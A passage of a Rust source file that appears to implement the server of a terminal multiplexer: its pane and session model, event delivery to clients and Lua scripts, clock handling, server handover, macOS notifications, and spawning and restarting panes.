//! The server: model, pane lifecycle, events, persistence and background tasks.

use crate::conn::ConnQueue;
use crate::handover::gate::{Gate, Tasks};
use crate::layout;
use crate::luahost::{self, ConfigState, Host, LuaHandle};
use crate::pty::{self, PaneInner, PaneRt, Spawn};
use crate::resume::{Go, Seen, Typed};
use crate::term::{self, TermEvent};
use crate::typed::{Agents, Ended, Going, NOTHING_THERE};
use crate::{git, procinfo, shellint, upload};
use lb_proto::model::{Direction, Node, Pane, Session, Status, StatusSource, StatusState, Tab};
use lb_proto::{ErrorCode, RpcError, StateSnapshot};
use parking_lot::{Mutex, MutexGuard, RwLock};
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, OnceLock, Weak};
use std::time::{Duration, Instant};
use tokio::sync::{Notify, SetOnce, oneshot};

pub const SCROLLBACK_FILE_CAP: usize = 4 << 20;

/// Events kept for scripts that cannot run yet; the oldest go first.
const MAX_UNHEARD: usize = 4096;

pub use lb_common::time::now_s;

#[derive(Debug)]
pub struct ApiErr {
    pub code: ErrorCode,
    pub message: String,
}

impl ApiErr {
    pub fn bad(m: impl Into<String>) -> ApiErr {
        ApiErr {
            code: ErrorCode::BadRequest,
            message: m.into(),
        }
    }
    pub fn not_found(m: impl Into<String>) -> ApiErr {
        ApiErr {
            code: ErrorCode::NotFound,
            message: m.into(),
        }
    }
    pub fn conflict(m: impl Into<String>) -> ApiErr {
        ApiErr {
            code: ErrorCode::Conflict,
            message: m.into(),
        }
    }
    pub fn internal(m: impl Into<String>) -> ApiErr {
        ApiErr {
            code: ErrorCode::Internal,
            message: m.into(),
        }
    }
    pub fn to_rpc(&self) -> RpcError {
        RpcError {
            code: self.code,
            message: self.message.clone(),
        }
    }
}

pub type ApiResult<T> = Result<T, ApiErr>;

/// The persisted model (`state.json`).
#[derive(Clone, Debug, Default, Serialize, Deserialize)]
pub struct Model {
    #[serde(default)]
    pub version: u32,
    pub sessions: Vec<Session>,
    pub panes: BTreeMap<u32, Pane>,
    /// Panes running the default interactive shell (they close when the shell exits).
    #[serde(default)]
    pub shells: BTreeSet<u32>,
    pub next_session: u64,
    pub next_tab: u64,
    pub next_pane: u32,
    #[serde(default)]
    pub active_session: Option<String>,
    /// State format (workspace::STATE_SCHEMA; 0 = before v0.6).
    #[serde(default)]
    pub schema: u32,
    /// Per-pane restore behaviour from layouts (v0.6, workspace.rs).
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub restore: BTreeMap<u32, crate::workspace::PaneRestore>,
    /// Agents that were typed into shells, while they run (typed.rs).
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub typed: BTreeMap<u32, Typed>,
}

impl Model {
    pub fn snapshot(&self) -> StateSnapshot {
        StateSnapshot {
            sessions: self.sessions.clone(),
            panes: self
                .panes
                .values()
                .map(|p| (p.id.clone(), p.clone()))
                .collect(),
        }
    }

    /// The pane runs an interactive shell, the default one or one that was named.
    pub fn is_shell(&self, num: u32) -> bool {
        let named = |p: &Pane| pty::is_interactive_shell(&p.command);
        self.shells.contains(&num) || self.panes.get(&num).is_some_and(named)
    }

    /// Repair layouts and drop dangling references.
    fn repair(&mut self) {
        for s in &mut self.sessions {
            for t in &mut s.tabs {
                let mut l = layout::sanitize(t.layout.clone());
                let mut ids = Vec::new();
                if let Some(n) = &l {
                    layout::leaves(n, &mut ids);
                }
                for id in ids {
                    let known = lb_proto::model::pane_number(&id)
                        .is_some_and(|n| self.panes.contains_key(&n));
                    if !known {
                        l = l.and_then(|n| layout::remove(n, &id));
                    }
                }
                t.layout = l.unwrap_or_else(|| layout::leaf(""));
            }
            s.tabs
                .retain(|t| !matches!(&t.layout, Node::Pane { pane } if pane.is_empty()));
            for t in &mut s.tabs {
                if !t
                    .active_pane
                    .as_ref()
                    .is_some_and(|p| layout::contains(&t.layout, p))
                {
                    let mut v = Vec::new();
                    layout::leaves(&t.layout, &mut v);
                    t.active_pane = v.into_iter().next();
                }
                if t.zoomed
                    .as_ref()
                    .is_some_and(|p| !layout::contains(&t.layout, p))
                {
                    t.zoomed = None;
                }
            }
            if !s
                .active_tab
                .as_ref()
                .is_some_and(|a| s.tabs.iter().any(|t| &t.id == a))
            {
                s.active_tab = s.tabs.first().map(|t| t.id.clone());
            }
        }
        self.sessions.retain(|s| !s.tabs.is_empty());
        let live: Vec<u32> = self
            .panes
            .keys()
            .copied()
            .filter(|n| self.locate(&format!("p{n}")).is_some())
            .collect();
        self.panes.retain(|n, _| live.contains(n));
        self.shells.retain(|n| live.contains(n));
        self.restore.retain(|n, _| live.contains(n));
        self.typed.retain(|n, _| live.contains(n));
        for n in &live {
            self.next_pane = self.next_pane.max(*n);
        }
    }

    /// Pane id or label → pane number.
    pub fn resolve(&self, target: &str) -> Option<u32> {
        if let Some(n) = lb_proto::model::pane_number(target)
            && self.panes.contains_key(&n)
        {
            return Some(n);
        }
        self.panes
            .values()
            .find(|p| p.label.as_deref() == Some(target))
            .and_then(|p| lb_proto::model::pane_number(&p.id))
    }

    /// (session index, tab index) holding a pane.
    pub fn locate(&self, pane_id: &str) -> Option<(usize, usize)> {
        for (si, s) in self.sessions.iter().enumerate() {
            for (ti, t) in s.tabs.iter().enumerate() {
                if layout::contains(&t.layout, pane_id) {
                    return Some((si, ti));
                }
            }
        }
        None
    }

    pub fn find_tab(&self, tab: &str) -> Option<(usize, usize)> {
        for (si, s) in self.sessions.iter().enumerate() {
            if let Some(ti) = s.tabs.iter().position(|t| t.id == tab) {
                return Some((si, ti));
            }
        }
        None
    }

    pub fn find_session(&self, s: &str) -> Option<usize> {
        self.sessions.iter().position(|x| x.id == s || x.name == s)
    }

    pub fn alloc_session(&mut self) -> String {
        self.next_session += 1;
        format!("s{}", self.next_session)
    }
    pub fn alloc_tab(&mut self) -> String {
        self.next_tab += 1;
        format!("t{}", self.next_tab)
    }
    pub fn alloc_pane(&mut self) -> u32 {
        self.next_pane += 1;
        self.next_pane
    }

    pub fn active_session_index(&self) -> Option<usize> {
        self.active_session
            .as_deref()
            .and_then(|s| self.find_session(s))
            .or(if self.sessions.is_empty() {
                None
            } else {
                Some(0)
            })
    }

    /// Remove a pane from the layout; drops empty tabs and sessions. Returns the removed pane meta.
    pub fn remove_pane(&mut self, num: u32) -> Option<Pane> {
        let id = format!("p{num}");
        if let Some((si, ti)) = self.locate(&id) {
            let s = &mut self.sessions[si];
            let tab = &mut s.tabs[ti];
            let before = layout::rects(&tab.layout)
                .into_iter()
                .find(|(p, _)| *p == id)
                .map(|(_, r)| r);
            let old = std::mem::replace(&mut tab.layout, layout::leaf(""));
            match layout::remove(old, &id) {
                Some(n) => {
                    tab.layout = n;
                    if tab.zoomed.as_deref() == Some(id.as_str()) {
                        tab.zoomed = None;
                    }
                    if tab.active_pane.as_deref() == Some(id.as_str()) || tab.active_pane.is_none()
                    {
                        tab.active_pane = before
                            .and_then(|r| {
                                layout::pane_at(&tab.layout, r.x + r.w / 2.0, r.y + r.h / 2.0)
                            })
                            .or_else(|| {
                                let mut v = Vec::new();
                                layout::leaves(&tab.layout, &mut v);
                                v.into_iter().next()
                            });
                    }
                }
                None => {
                    let tid = s.tabs.remove(ti).id;
                    if s.active_tab.as_deref() == Some(tid.as_str()) {
                        s.active_tab = s
                            .tabs
                            .get(ti.min(s.tabs.len().saturating_sub(1)))
                            .map(|t| t.id.clone());
                    }
                    if s.tabs.is_empty() {
                        let sid = self.sessions.remove(si).id;
                        if self.active_session.as_deref() == Some(sid.as_str()) {
                            self.active_session = self.sessions.first().map(|s| s.id.clone());
                        }
                    }
                }
            }
        }
        self.shells.remove(&num);
        self.typed.remove(&num);
        self.panes.remove(&num)
    }
}

/// What a new pane should run.
#[derive(Clone, Debug, Default)]
pub struct NewPane {
    pub cwd: Option<String>,
    /// None = the default login shell.
    pub command: Option<Vec<String>>,
    pub env: Vec<(String, String)>,
    pub label: Option<String>,
    pub cols: u16,
    pub rows: u16,
}

pub struct Options {
    pub home: PathBuf,
    /// None = default port (falls back to any free port if taken); Some(0) = pick.
    pub port: Option<u16>,
    pub listen: String,
    pub no_restore: bool,
    /// Serve TLS (wss://) on the TCP port even on loopback. Always on for non-loopback `listen`.
    pub tls: bool,
}

impl Default for Options {
    /// The data dir from `$LADYBIRD_HOME` (or `~/.ladybird`), default port, loopback, no TLS.
    /// Callers set what they need and use `..Default::default()`, so new fields don't break them.
    fn default() -> Options {
        Options {
            home: crate::default_home(),
            port: None,
            listen: "127.0.0.1".into(),
            no_restore: false,
            tls: false,
        }
    }
}

pub struct Server {
    pub home: PathBuf,
    pub socket: PathBuf,
    pub token: String,
    pub started_at: u64,
    /// The same moment on the clock nobody can set.
    started_up_ms: u64,
    pub hostname: String,
    pub port: std::sync::atomic::AtomicU32,
    pub model: Mutex<Model>,
    pub panes: Mutex<HashMap<u32, Arc<PaneRt>>>,
    pub conns: Mutex<Vec<Arc<ConnQueue>>>,
    next_conn: AtomicU64,
    pub state_dirty: Notify,
    /// Write-ahead journal of the model (crash-only persistence).
    pub journal: Arc<crate::journal::Journal>,
    /// Wakes [`scroll_flusher`]: scrollback to save or to compress.
    pub scroll_dirty: Notify,
    /// The old scrollback of a pane has grown a lot ([`hot_memory_saver`]).
    pub(crate) hot_grew: Notify,
    /// All panes together hold more than [`HOT_LIMIT`].
    pub(crate) hot_over: AtomicBool,
    /// A pane was closed: give its memory back at the next round of [`scroll_flusher`].
    freed: AtomicBool,
    pub tick: Notify,
    /// When [`ticker`] looks at the panes next, see [`Server::look_by`].
    ticker_until: AtomicU64,
    epoch: Instant,
    pub config: RwLock<ConfigState>,
    /// The scripts of `init.lua` ([`Server::scripts`]).
    pub lua: SetOnce<LuaHandle>,
    /// request id → (connection id, reply)
    pub ui_pending: Mutex<HashMap<String, (u64, oneshot::Sender<Value>)>>,
    next_ui: AtomicU64,
    pub uploads: upload::Uploads,
    pub git: OnceLock<git::GitWorker>,
    /// Command history store (history.rs); unset in unit tests that build a bare Server.
    pub history: OnceLock<Arc<crate::history::History>>,
    /// Share tokens, presence and input taps (share.rs).
    pub shares: crate::share::Shares,
    /// Names of a reverse proxy that may ask for the web client (hosts.rs, v0.8).
    pub hosts: crate::hosts::Hosts,
    /// Devices that get an alert when a pane waits (push).
    pub(crate) push: crate::push::Push,
    pub shutting: AtomicBool,
    pub shutdown: Notify,
    pub rt: tokio::runtime::Handle,
    last_osa: Mutex<Option<Instant>>,
    /// Attention settings (attention.rs, v0.6).
    pub attn: crate::attention::Shared,
    /// Closed panes that can still be brought back (closed.rs, v0.7).
    pub closed: crate::closed::Closed,
    /// Is saving to disk working (journal.rs, v0.7).
    pub save: crate::journal::SaveHealth,
    /// One task, several agents (fleet/mod.rs).
    pub fleets: crate::fleet::Fleets,
    /// Agents that go on with a conversation, and those in shells that have just ended (typed.rs).
    pub going_on: Mutex<HashMap<u32, Going>>,
    pub ended: Mutex<HashMap<u32, Ended>>,
    /// The computer's clock against the time since it started, in milliseconds, as the `since`
    /// times in the model have it (`redate`).
    clock_offset: Mutex<i128>,
    /// Notices raised while no client was listening (`tell`).
    notices: Mutex<Vec<(String, String)>>,
    /// Whoever changes something is inside for as long as that takes, so that there is a moment when nobody
    /// is, and another server can go on from here (handover/mod.rs).
    pub gate: Arc<Gate>,
    /// The tasks that read and write connections, or wait for new ones.
    pub tasks: Arc<Tasks>,
    /// `Some` while no script can run: the events that they get later.
    unheard: Mutex<Option<Vec<(String, Value)>>>,
    /// How this server came to go on for another one.
    pub last_restart: OnceLock<lb_proto::Restarted>,
    /// What only `run` has, for the server after this one.
    #[cfg(unix)]
    pub(crate) own: OnceLock<crate::handover::Own>,
}

impl Server {
    /// How long this server runs, whatever happened to the computer's clock.
    pub fn uptime_s(&self) -> u64 {
        let now = crate::shareclock::now().up_ms;
        now.saturating_sub(self.started_up_ms) / 1000
    }

    /// The computer's clock may have been set: move the times since when panes are in their state
    /// by as much, so that "how long" stays right for everyone who subtracts them from it.
    pub fn redate(&self) {
        self.redate_at(&crate::shareclock::now());
    }

    fn redate_at(&self, now: &crate::shareclock::Reading) {
        let by = {
            let mut last = self.clock_offset.lock();
            let offset = i128::from(now.wall_ms) - i128::from(now.up_ms);
            // Less than this is a time server at work, or this thread was interrupted between
            // reading the two.
            if (offset - *last).abs() < 2000 {
                return;
            }
            let by = (offset - *last) / 1000;
            *last += by * 1000;
            by
        };
        let shift = |t: &mut u64| {
            if *t != 0 {
                let moved = (i128::from(*t) + by).max(1);
                *t = u64::try_from(moved).unwrap_or(u64::MAX);
            }
        };
        let rts: Vec<Arc<PaneRt>> = self.panes.lock().values().cloned().collect();
        for rt in rts {
            rt.inner.lock().attn.redate(shift);
        }
        for p in self.model.lock().panes.values_mut() {
            shift(&mut p.status.since);
            shift(&mut p.attention.since);
        }
        self.changed();
    }

    pub fn new(home: PathBuf, token: String, rt: tokio::runtime::Handle) -> Server {
        let journal = Arc::new(crate::journal::Journal::new(&home));
        let clock = crate::shareclock::now();
        Server {
            #[cfg(unix)]
            socket: home.join("ladybird.sock"),
            #[cfg(windows)]
            socket: std::path::PathBuf::from(crate::windows::pipe_name(&home)),
            uploads: upload::Uploads::new(home.join("uploads")),
            shares: crate::share::Shares::load(&home),
            hosts: crate::hosts::Hosts::load(&home),
            push: crate::push::Push::load(&home),
            fleets: crate::fleet::Fleets::load(&home),
            going_on: Mutex::default(),
            ended: Mutex::default(),
            home,
            token,
            started_at: now_s(),
            started_up_ms: clock.up_ms,
            clock_offset: Mutex::new(i128::from(clock.wall_ms) - i128::from(clock.up_ms)),
            hostname: procinfo::hostname(),
            port: std::sync::atomic::AtomicU32::new(0),
            model: Mutex::new(Model {
                version: 1,
                schema: crate::workspace::STATE_SCHEMA,
                ..Default::default()
            }),
            panes: Mutex::new(HashMap::new()),
            conns: Mutex::new(Vec::new()),
            next_conn: AtomicU64::new(0),
            state_dirty: Notify::new(),
            journal,
            scroll_dirty: Notify::new(),
            hot_grew: Notify::new(),
            hot_over: AtomicBool::new(false),
            freed: AtomicBool::new(false),
            tick: Notify::new(),
            ticker_until: AtomicU64::new(NO_END),
            epoch: Instant::now(),
            config: RwLock::new(ConfigState::default()),
            lua: SetOnce::new(),
            ui_pending: Mutex::new(HashMap::new()),
            next_ui: AtomicU64::new(0),
            git: OnceLock::new(),
            history: OnceLock::new(),
            shutting: AtomicBool::new(false),
            shutdown: Notify::new(),
            rt,
            last_osa: Mutex::new(None),
            attn: Default::default(),
            closed: Default::default(),
            save: Default::default(),
            notices: Default::default(),
            gate: Default::default(),
            tasks: Default::default(),
            unheard: Default::default(),
            last_restart: OnceLock::new(),
            #[cfg(unix)]
            own: OnceLock::new(),
        }
    }

    /// The server that goes on where the one that wrote `doc` has stopped. Panes, clients and what else needs
    /// this one to exist come after (`handover::adopt`).
    #[cfg(unix)]
    pub(crate) fn go_on_from(
        home: PathBuf,
        doc: &crate::handover::doc::Doc,
        rt: tokio::runtime::Handle,
    ) -> Server {
        let mut srv = Server::new(home, doc.token.clone(), rt);
        srv.started_at = doc.started_at;
        srv.started_up_ms = doc.started_up_ms;
        srv.model = Mutex::new(doc.model.clone());
        srv.next_conn = AtomicU64::new(doc.next_conn);
        srv.next_ui = AtomicU64::new(doc.next_ui);
        srv.notices = Mutex::new(doc.notices.clone());
        srv.unheard = Mutex::new(Some(doc.events.clone()));
        let agents = crate::handover::soft::take::<Agents>("agents", &doc.agents);
        let agents = agents.unwrap_or_default();
        srv.going_on = Mutex::new(agents.going_on);
        srv.ended = Mutex::new(agents.ended);
        let config = crate::handover::soft::take::<ConfigState>("config", &doc.config);
        if let Some(cfg) = config {
            lb_term::graphics::Budget::global()
                .set_cap_setting(cfg.result.settings.get("graphics_max_mb"));
            srv.attn.reload(&cfg.result.settings);
            srv.config = RwLock::new(cfg);
        }
        srv
    }

    /// The parts of the document that only this file can see, for the server after this one.
    #[cfg(unix)]
    pub(crate) fn describe(&self, doc: &mut crate::handover::doc::Doc) {
        doc.started_at = self.started_at;
        doc.started_up_ms = self.started_up_ms;
        doc.next_conn = self.next_conn.load(Ordering::Relaxed);
        doc.next_ui = self.next_ui.load(Ordering::Relaxed);
        doc.restarts = self.last_restart.get().map_or(0, |r| r.number);
        doc.notices = self.notices.lock().clone();
        doc.events = self.unheard.lock().clone().unwrap_or_default();
        doc.agents = crate::handover::soft::give(&Agents {
            going_on: self.going_on.lock().clone(),
            ended: self.ended.lock().clone(),
        });
    }

    /// The scripts, for somebody who has asked for one. After a change of the program (src/handover) they are
    /// read while everything else goes on already: that is waited for.
    pub async fn scripts(&self) -> Result<&LuaHandle, String> {
        const LONG: Duration = Duration::from_secs(30);
        let there = tokio::time::timeout(LONG, self.lua.wait()).await;
        there.map_err(|_| "config host not running".to_string())
    }

    /// Scripts get no events from now on, because none of them can run.
    #[cfg(unix)]
    pub(crate) fn hold_events(&self) {
        self.unheard.lock().get_or_insert_default();
    }

    /// They can again: here is what has happened meanwhile.
    pub(crate) fn release_events(&self) {
        let mut unheard = self.unheard.lock();
        let held = unheard.take().unwrap_or_default();
        if let Some(l) = self.lua.get() {
            for (kind, data) in held.iter().filter(|(k, _)| l.wants(k)) {
                l.emit(kind, data);
            }
        }
    }

    pub fn new_conn(&self) -> Arc<ConnQueue> {
        let c = ConnQueue::new(self.next_conn.fetch_add(1, Ordering::Relaxed) + 1);
        self.conns.lock().push(c.clone());
        c
    }

    /// Connection gone: detach everything, cancel its UI prompts.
    pub fn drop_conn(&self, c: &Arc<ConnQueue>) {
        c.close();
        self.conns.lock().retain(|x| !Arc::ptr_eq(x, c));
        // Prompts shown on this connection are cancelled (Lua sees nil).
        self.ui_pending.lock().retain(|_, (cid, _)| *cid != c.id);
        let attached: Vec<u32> = c.attached.lock().drain().collect();
        for n in attached {
            if let Some(rt) = self.pane_rt(n) {
                rt.detach(c);
            }
        }
        self.shares.forget_conn(c.id);
    }

    pub fn conn_by_id(&self, id: u64) -> Option<Arc<ConnQueue>> {
        self.conns.lock().iter().find(|c| c.id == id).cloned()
    }

    pub fn pane_rt(&self, num: u32) -> Option<Arc<PaneRt>> {
        self.panes.lock().get(&num).cloned()
    }

    pub fn resolve(&self, target: &str) -> ApiResult<u32> {
        self.model
            .lock()
            .resolve(target)
            .ok_or_else(|| ApiErr::not_found(format!("no pane {target}")))
    }

    /// A pane's terminal, for a request that cannot do without.
    pub fn terminal(&self, num: u32) -> ApiResult<Arc<PaneRt>> {
        self.pane_rt(num)
            .ok_or_else(|| ApiErr::not_found("pane has no terminal"))
    }

    /// Model changed (call after releasing the model lock): coalesced `state.changed` + a
    /// journal commit (batched, see journal.rs).
    pub fn changed(&self) {
        self.state_dirty.notify_one();
        self.journal.note_change();
    }

    /// Default pane command: `settings.shell` (argv array) or `$SHELL -l`.
    pub fn default_command(&self) -> Vec<String> {
        let cfg = self.config.read();
        let from_cfg: Option<Vec<String>> =
            cfg.result.settings.get("shell").and_then(|v| match v {
                Value::Array(a) => a
                    .iter()
                    .map(|x| x.as_str().map(String::from))
                    .collect::<Option<Vec<_>>>(),
                Value::String(s) if !s.is_empty() => Some(vec![s.clone()]),
                _ => None,
            });
        from_cfg
            .filter(|v| !v.is_empty())
            .unwrap_or_else(pty::default_shell_argv)
    }

    /// Setting `scrollback_lines` (panes started from now on).
    fn scrollback_lines(&self) -> usize {
        self.config
            .read()
            .result
            .settings
            .get("scrollback_lines")
            .and_then(Value::as_f64)
            .filter(|n| n.is_finite() && *n >= 0.0)
            .map_or(pty::SCROLLBACK_LINES, |n| {
                (n as usize).min(pty::MAX_SCROLLBACK_LINES)
            })
    }

    pub fn setting_bool(&self, key: &str, default: bool) -> bool {
        self.config
            .read()
            .result
            .settings
            .get(key)
            .and_then(Value::as_bool)
            .unwrap_or(default)
    }

    // ---------- events ----------

    pub fn emit(&self, kind: &str, data: Value) {
        let targets: Vec<(Arc<ConnQueue>, Option<String>)> = self
            .conns
            .lock()
            .iter()
            .filter_map(|c| c.wants(kind).map(|f| (c.clone(), f.session)))
            .collect();
        if !targets.is_empty() {
            let msg: Arc<str> = json!({ "event": kind, "data": &data }).to_string().into();
            let mut pane_session: Option<Option<String>> = None;
            for (c, session) in targets {
                // Share-token connections get a filtered view, or nothing.
                if let Some(g) = c.grant.get() {
                    if let Some(m) = crate::share::scoped_event(self, g, kind, &data) {
                        c.push_event(m, kind == "state.changed");
                    }
                    continue;
                }
                if let Some(want) = session
                    && kind != "state.changed"
                {
                    let ps = pane_session.get_or_insert_with(|| {
                        let m = self.model.lock();
                        data.get("pane")
                            .and_then(Value::as_str)
                            .and_then(|p| m.locate(p))
                            .map(|(si, _)| m.sessions[si].id.clone())
                    });
                    if let Some(ps) = ps
                        && *ps != want
                    {
                        continue;
                    }
                }
                c.push_event(msg.clone(), kind == "state.changed");
            }
        }
        // The lock keeps them in order.
        let mut unheard = self.unheard.lock();
        let l = self.lua.get();
        match &mut *unheard {
            // Without scripts so far, any of them may want it.
            Some(list) if l.is_none_or(|l| l.wants(kind)) => {
                if list.len() == MAX_UNHEARD {
                    list.remove(0);
                }
                list.push((kind.to_string(), data));
            }
            Some(_) => {}
            None => {
                if let Some(l) = l.filter(|l| l.wants(kind)) {
                    l.emit(kind, &data);
                }
            }
        }
    }

    /// A notice about the server itself (saving broke, state was recovered). With no client
    /// listening it waits for the first one ([`Server::take_notices`]).
    pub fn tell(&self, title: &str, body: &str) {
        let heard = self
            .conns
            .lock()
            .iter()
            .any(|c| c.grant.get().is_none() && c.wants("notify").is_some());
        if !heard {
            let mut n = self.notices.lock();
            n.retain(|(t, _)| t != title);
            if n.len() < 16 {
                n.push((title.into(), body.into()));
            }
        }
        self.notify(None, title, body);
    }

    /// Notices nobody has seen yet, for a client that just subscribed to `notify`.
    pub fn take_notices(&self) -> Vec<(String, String)> {
        std::mem::take(&mut *self.notices.lock())
    }

    pub fn notify(&self, pane: Option<&str>, title: &str, body: &str) {
        self.emit(
            "notify",
            json!({ "pane": pane, "title": title, "body": body }),
        );
        self.notify_fallback(title, body);
    }

    /// No GUI listening: silent native notification (macOS), at most one per 5 s. Only when
    /// the user opted in with `notifications = true` (off by default, docs/attention.md).
    fn notify_fallback(&self, title: &str, body: &str) {
        if !cfg!(target_os = "macos")
            || std::env::var_os("LADYBIRD_NO_OSASCRIPT").is_some()
            || !self.setting_bool("notifications", false)
        {
            return;
        }
        if self
            .conns
            .lock()
            .iter()
            .any(|c| c.wants("notify").is_some())
        {
            return;
        }
        {
            let mut last = self.last_osa.lock();
            if last.is_some_and(|t| t.elapsed() < Duration::from_secs(5)) {
                return;
            }
            *last = Some(Instant::now());
        }
        let esc = |s: &str| -> String {
            s.chars()
                .filter(|c| !c.is_control())
                .take(200)
                .collect::<String>()
                .replace('\\', "\\\\")
                .replace('"', "\\\"")
        };
        let script = format!(
            "display notification \"{}\" with title \"{}\"",
            esc(body),
            esc(title)
        );
        let mut c = std::process::Command::new("/usr/bin/osascript");
        c.arg("-e")
            .arg(script)
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null());
        if let Ok(mut c) = crate::handover::spawn(&mut c) {
            let _ = std::thread::Builder::new()
                .stack_size(32 * 1024)
                .spawn(move || c.wait());
        }
    }

    // ---------- pane lifecycle ----------

    /// Insert a pane into the model (caller places it in a layout). Returns its number.
    pub fn meta_pane(&self, m: &mut Model, spec: &NewPane, num: u32) -> ApiResult<Pane> {
        // `p7` always means pane 7: a label like that would catch what is meant for it once
        // pane 7 is gone.
        if let Some(l) = &spec.label
            && lb_proto::model::pane_number(l).is_some()
        {
            return Err(ApiErr::bad("a label may not look like a pane id"));
        }
        if let Some(l) = &spec.label
            && m.panes
                .values()
                .any(|p| p.label.as_deref() == Some(l.as_str()))
        {
            return Err(ApiErr::conflict(format!("label {l} is taken")));
        }
        let shell = spec.command.is_none();
        let command = spec
            .command
            .clone()
            .unwrap_or_else(|| self.default_command());
        let cwd = spec
            .cwd
            .clone()
            .filter(|c| Path::new(c).is_dir())
            .unwrap_or_else(pty::home_dir);
        let agent = term::detect_agent(&agent_cmdline(&command));
        let pane = Pane {
            id: format!("p{num}"),
            label: spec.label.clone().filter(|l| !l.is_empty()),
            title: default_title(&command),
            cwd,
            command,
            pid: None,
            cols: if spec.cols == 0 { 80 } else { spec.cols },
            rows: if spec.rows == 0 { 24 } else { spec.rows },
            status: Status {
                state: StatusState::Idle,
                reason: None,
                since: now_s(),
                source: StatusSource::Heuristic,
            },
            agent,
            exit_code: None,
            resume: None,
            created_at: now_s(),
            git: None,
            lineage: None,
            attention: Default::default(),
        };
        m.panes.insert(num, pane.clone());
        if shell {
            m.shells.insert(num);
        }
        Ok(pane)
    }

    /// Start the runtime of a pane already in the model. On failure the pane is removed.
    pub fn start_pane(
        self: &Arc<Self>,
        num: u32,
        env: Vec<(String, String)>,
        prelude: Option<&[u8]>,
    ) -> ApiResult<Pane> {
        let Some(pane) = self.model.lock().panes.get(&num).cloned() else {
            return Err(ApiErr::not_found("pane vanished"));
        };
        let rt = PaneRt::with_scrollback(
            num,
            pane.cols,
            pane.rows,
            pane.agent,
            self.scrollback_lines(),
        );
        rt.set_shell(&pane.command);
        if let Err(e) = pty::spawn_parser(self, &rt) {
            self.model.lock().remove_pane(num);
            return Err(ApiErr::internal(format!("thread: {e}")));
        }
        if let Some(p) = prelude {
            rt.inject(p);
        }
        self.panes.lock().insert(num, rt.clone());
        match self.spawn_into(&rt, &pane.command, &pane.cwd, env, pane.cols, pane.rows) {
            Ok(pid) => {
                let mut m = self.model.lock();
                let out = m.panes.get_mut(&num).map(|p| {
                    p.pid = pid;
                    p.clone()
                });
                drop(m);
                if let Some(g) = self.git.get() {
                    g.request(&pane.id, &pane.cwd);
                }
                self.changed();
                out.ok_or_else(|| ApiErr::not_found("pane vanished"))
            }
            Err(e) => {
                self.panes.lock().remove(&num);
                self.model.lock().remove_pane(num);
                self.changed();
                Err(ApiErr::internal(crate::limits::explain_spawn(&e)))
            }
        }
    }

    fn spawn_into(
        self: &Arc<Self>,
        rt: &Arc<PaneRt>,
        command: &[String],
        cwd: &str,
        mut env: Vec<(String, String)>,
        cols: u16,
        rows: u16,
    ) -> anyhow::Result<Option<u32>> {
        let mut argv = pty::resolve_argv(command.to_vec());
        rt.set_shell(&argv);
        if Seen::of(&agent_cmdline(command), None).is_some_and(|s| !s.task) {
            rt.inner.lock().attn.on_idle_agent();
        }
        // Only interactive shells get the integration (never `sh -c ...` or scripts).
        if pty::is_interactive_shell(&argv)
            && self.setting_bool("shell_integration", true)
            && (shellint::installed(&self.home, &argv) || shellint::install(&self.home).is_ok())
        {
            let (a, e) = shellint::inject(&self.home, &argv, &|k| std::env::var(k).ok());
            argv = a;
            env.extend(e);
        }
        pty::start(
            self,
            rt,
            Spawn {
                argv,
                cwd,
                env,
                cols,
                rows,
            },
        )
    }

    /// Start a new pane that may go on with a conversation (resume.rs). `prelude` is shown first.
    pub fn start_going(
        self: &Arc<Self>,
        num: u32,
        env: Vec<(String, String)>,
        mut prelude: Vec<u8>,
        go: Option<Go>,
    ) -> ApiResult<Pane> {
        if let Some(go) = &go {
            prelude.extend_from_slice(&dim(&go.note));
            self.goes_on(num, go);
        }
        let prelude = (!prelude.is_empty()).then_some(prelude.as_slice());
        let pane = self.start_pane(num, env, prelude)?;
        if go.is_some_and(|g| g.asks)
            && let Some(rt) = self.pane_rt(num)
        {
            self.asks_which(&rt);
        }
        Ok(pane)
    }

    /// The program of pane `num` is about to start with `go`.
    pub fn goes_on(&self, num: u32, go: &Go) {
        let since = Going::Since(Instant::now(), go.clone());
        self.going_on.lock().insert(num, since);
    }

    /// Nobody typed into the pane since its program was started.
    pub fn untouched(&self, num: u32) -> bool {
        let typed = |rt: Arc<PaneRt>| rt.inner.lock().tracker.last_input().is_some();
        !self.pane_rt(num).is_some_and(typed)
    }

    /// The agent in this pane shows its conversations. The user sees which panes wait for that.
    fn asks_which(&self, rt: &Arc<PaneRt>) {
        let which = lb_proto::model::WHICH;
        self.track(rt, |i| i.tracker.on_notify(Instant::now(), which));
        crate::attention::with(self, rt, |_| {});
    }

    /// `data` is typed into a pane. Enter ends the wait for a choice.
    pub fn may_choose(&self, rt: &Arc<PaneRt>, data: &[u8]) {
        if crate::ask::Keys::enter(data) {
            self.track(rt, |i| i.tracker.on_chosen(Instant::now()));
        }
    }

    /// Start the pane's command again in place (keeps scrollback).
    pub fn restart_pane(self: &Arc<Self>, num: u32) -> ApiResult<Pane> {
        let rules = self.config.read().resume_rules.clone();
        let still = self.untouched(num);
        let go = crate::resume::once_again(&self.model.lock(), num, &rules, still);
        let mut text = RESTARTED.to_vec();
        if let Some(go) = &go {
            text.extend_from_slice(&dim(&go.note));
        }
        let pane = self.respawn(num, go.as_ref(), &text)?;
        if go.is_some_and(|g| g.asks)
            && let Some(rt) = self.pane_rt(num)
        {
            self.asks_which(&rt);
        }
        Ok(pane)
    }

    /// Start the program of a pane in place, below `text`: what `go` says, else its command.
    fn respawn(self: &Arc<Self>, num: u32, go: Option<&Go>, text: &[u8]) -> ApiResult<Pane> {
        let rt = self
            .pane_rt(num)
            .ok_or_else(|| ApiErr::not_found("no such pane"))?;
        rt.kill();
        rt.renew(text);
        // Nothing about the old program is published from here on.
        let mut done = rt.published.lock();
        let pane = {
            let mut m = self.model.lock();
            let shell = m.is_shell(num);
            m.typed.remove(&num);
            let p = m
                .panes
                .get_mut(&num)
                .ok_or_else(|| ApiErr::not_found("no such pane"))?;
            if let Some(go) = go {
                p.command = go.command.clone();
            } else if shell {
                // An agent that was typed into it has ended with it.
                p.agent = None;
                p.resume = None;
